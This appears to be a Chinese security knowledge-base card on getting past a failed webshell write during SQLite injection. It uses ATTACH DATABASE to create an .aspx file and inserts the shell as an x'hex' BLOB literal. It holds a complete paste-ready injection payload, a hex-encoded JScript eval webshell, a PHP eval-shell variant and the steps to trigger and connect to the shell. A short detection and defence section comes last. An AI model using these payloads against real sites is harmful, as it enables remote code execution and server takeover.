---
id: web-generic-sqli-sqlite-hex-blob-literal-x-webshell-write
title: SQLite 注入写 WebShell 内容落地为空/不执行时改用 x'hex' BLOB 字面量：0x 是整数会报 hex literal too big，x'...' 按原始字节写入代码
type: scenario
domain: web
path: web/generic/sqli
technique: sqlite-hex-blob-literal-x-webshell-insert
tags:
- sqli
- sqlite
- webshell
- hex
- blob
- insert
- encoding-mismatch
- x-literal
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T06:48:26+08:00'
  notes: 已对照原文与 21 张本地图逐张核对：直接文本 INSERT 写 aspx 为空/不执行（图 12）、ATTACH 跨库复制到 txt 报 attached databases must use the same text encoding（图 14 目标为 fp.txt）、aspx 库复制后原样输出不执行（图 16）、网站生成 txt 库字节为 UTF-16LE（图 17：74 00 65 00 73 00 74 00 20 00）、0x 写法本地报 hex literal too big 与 Web 报 unrecognized token（图 18-19）、x 单引号十六进制 BLOB 字面量写入成功（图 20）均与原文一致；本次审校已修正卡片中编码报错示例目标（应为 fp.txt 而非 fp2.aspx）与十六进制串字节数；未在本地复现
url: /docs/web/generic/sqli/web-generic-sqli-sqlite-hex-blob-literal-x-webshell-write/
draft: false
kb_aliases:
- SQLite x'hex' 写 WebShell
- SQLite 十六进制字面量写 shell
- SQLite BLOB 字面量 x'...'
- hex literal too big
- SQLite 写 webshell 内容为空
- attached databases must use the same text encoding as main database
---

## 一句话结论

SQLite 注入用 `INSERT ... VALUES ('<shell 代码>')` 写 WebShell 时，含 `<%@ %>`、引号、尖括号等符号的代码会写入为空或落地不执行；把 shell 内容转成十六进制并写成 SQLite 的 BLOB 字面量 `x'3c2540...'`（不是 `0x3c...`——`0x` 在 SQLite 里是整数，会报 `hex literal too big` / `unrecognized token`）即可按原始字节精确落盘，ASPX/PHP 代码被正常解析执行，原文实际环境写入成功并用 webshell 客户端连接。

## 原理

- **直接文本 INSERT 的坑**：原文实际环境用 `INSERT INTO pwn.exp (dataz) VALUES ('<%@ Page Language="Jscript"%>...')` 写 `.aspx`，文件能生成但 shell 不执行；先写 `.txt` 下载后用数据库管理工具打开，`dataz` 列为空（图 12），把内容换成 `test` 就能写入——说明 shell 代码中的某些符号使 INSERT 写入为空/失败（原文尝试转义均未解决）。
- **跨库搬运的编码坑**：试图把本地生成含 shell 的 jpg 库上传后 `ATTACH` 搬运（`ATTACH DATABASE '...jpg' AS pwn1;ATTACH DATABASE '...\web\fp.txt' AS pwn2;create TABLE pwn2.exp(dataz text);insert into pwn2.exp select * from pwn1.exp;--`，图 14），报 `System.Data.SQLite.SQLiteException: SQLite error attached databases must use the same text encoding as main database`（图 14：附库与主库文本编码必须一致）。改用“先在 Web 根生成 jpg 库 → 下载本地插数据再上传 → `insert into pwn2.exp select * from pwn1.exp` 到 aspx 库（`...\web\fp2.aspx`，图 16）”后写入成功但 ASPX 代码被原样输出不执行。
- **网站生成库与本地库的字节差异**：十六进制对比网站生成与本地生成的 txt 库（图 17）：本地 `74 65 73 74 20`（`test `），网站生成 `74 00 65 00 73 00 74 00 20 00`（UTF-16LE，字符间夹 `00`，原文描述为“多了一个空格”），即网站端写入的文本编码与本地不同；代码字节形态不对，ASP.NET 就不会解析。
- **0x 不是 SQLite 的十六进制字符串**：`INSERT ... VALUES (0x3c2540...)` 里 `0x...` 是整数字面量，本地 `sqlite3` 报 `Error: hex literal too big: 0x3c2540...`（图 19），Web 端同样失败（图 18，`unrecognized token`）。
- **正确写法 `x'...'`**：SQLite 的 BLOB 字面量语法是 `x'hex'`（单引号），每个字节两位十六进制。用 `x'...'` 写入 BLOB 不经过文本编码转换，直接把 ASCII 代码字节写进数据页；生成的数据库文件里就是正常编码的 ASPX/PHP 代码，访问即被脚本引擎解析（图 20 成功写入 shell；图 21 客户端连接）。

## 触发条件

- 同 ATTACH 写文件链：SQLite 注入可执行堆叠语句、Web 目录可写、生成文件后缀会被脚本引擎解析。
- 直接文本 INSERT 写 shell 失败：内容为空、被原样输出不执行，或跨库复制报文本编码不一致时适用。
- 注入点 SQL 长度足够容纳约 2 倍长的十六进制串；过短时分次 INSERT/UPDATE 或换短 shell。

## 利用步骤

1. 确认直接文本写 shell 失败：写 `.txt` 下载查看数据列为空（图 12），或 `.aspx` 访问只原样输出代码（图 16）。
2. 将 shell 代码转为十六进制：`<%@ Page Language="Jscript"><%eval(Request.Item["pass"],"unsafe");%>` →
   `x'3c25402050616765204c616e67756167653d224a736372697074223e3c256576616c28526571756573742e4974656d5b2270617373225d2c22756e7361666522293b253e'`
3. 注入：`';ATTACH DATABASE 'c:\WebSite\css.aspx' AS pwn;create TABLE pwn.exp(dataz text);insert INTO pwn.exp(dataz) VALUES (x'3c2540...');--`
4. 访问 `http://target/css.aspx?pass=Response.Write(">SUCCESS")`，回显即成功；用 webshell 客户端连接。

## PoC

```text
';ATTACH DATABASE 'c:\WebSite\css.aspx' AS pwn;create TABLE pwn.exp(dataz text);insert INTO pwn.exp(dataz) VALUES (x'3c25402050616765204c616e67756167653d224a736372697074223e3c256576616c28526571756573742e4974656d5b2270617373225d2c22756e7361666522293b253e');--
```

十六进制对应原文：`<%@ Page Language="Jscript"><%eval(Request.Item["pass"],"unsafe");%>`。

错误写法（原文实测失败）：

```sql
-- 0x 是整数不是 hex 字符串；本地 sqlite3 报 Error: hex literal too big: 0x3c2540...
insert INTO pwn.exp (dataz) VALUES (0x3c25402050616765204c616e67756167653d224a736372697074223e3c256576616c28526571756573742e4974656d5b2270617373225d2c22756e7361666522293b253e);
```

跨库复制尝试（原文失败，报文本编码不一致）：

```text
';ATTACH DATABASE 'd:\...\Upload\201707\19\201707191658136204.jpg' AS pwn1;ATTACH DATABASE 'd:\...\web\fp.txt' AS pwn2;create TABLE pwn2.exp(dataz text);insert into pwn2.exp select * from pwn1.exp;--
-- SQLite error attached databases must use the same text encoding as main database
```

## 变体与关联

- 关联：[[web-generic-sqli-sqlite-injection-attach-database-arbitrary-ext-webshell]]（本卡为其写 shell 失败时的落地修正）；既有 ATTACH 写文件链 [[web-generic-sqli-sqlite-attach-database-php-webshell-proxy-ssrf]]、[[web-generic-sqli-sqlite-attach-database-write-template-include]]、[[web-generic-sqli-finfo-filetype-quote-injection]]。
- 变体：SQLite `x'...'` BLOB 的其它用法，如 `CAST(x'...' AS TEXT)`、BLOB 比较/子串；写 PHP 马同样把 `<?php eval($_GET[1]);?>` 转 hex 插入。
- 边界：注入点长度不足时拆分多次 `INSERT` 或 `UPDATE ... SET dataz = dataz || x'...'` 拼接；列声明为 `text` 时 SQLite 也允许存 BLOB 值（动态类型）；仍须满足 ATTACH 写任意后缀且被解析的前提。

## 检测与防御

- 同 ATTACH 写文件防御：参数化查询、禁止堆叠语句、Web 根对进程只读、关闭详细错误。
- 检测：SQL 中出现 `ATTACH DATABASE` 且伴随 `x'`+长十六进制串的 `INSERT`/`UPDATE`；请求参数或响应中出现 `x'3c`、`3c2540`（`<%`）等特征；Web 目录出现 `SQLite format 3` 头的脚本文件并被访问。
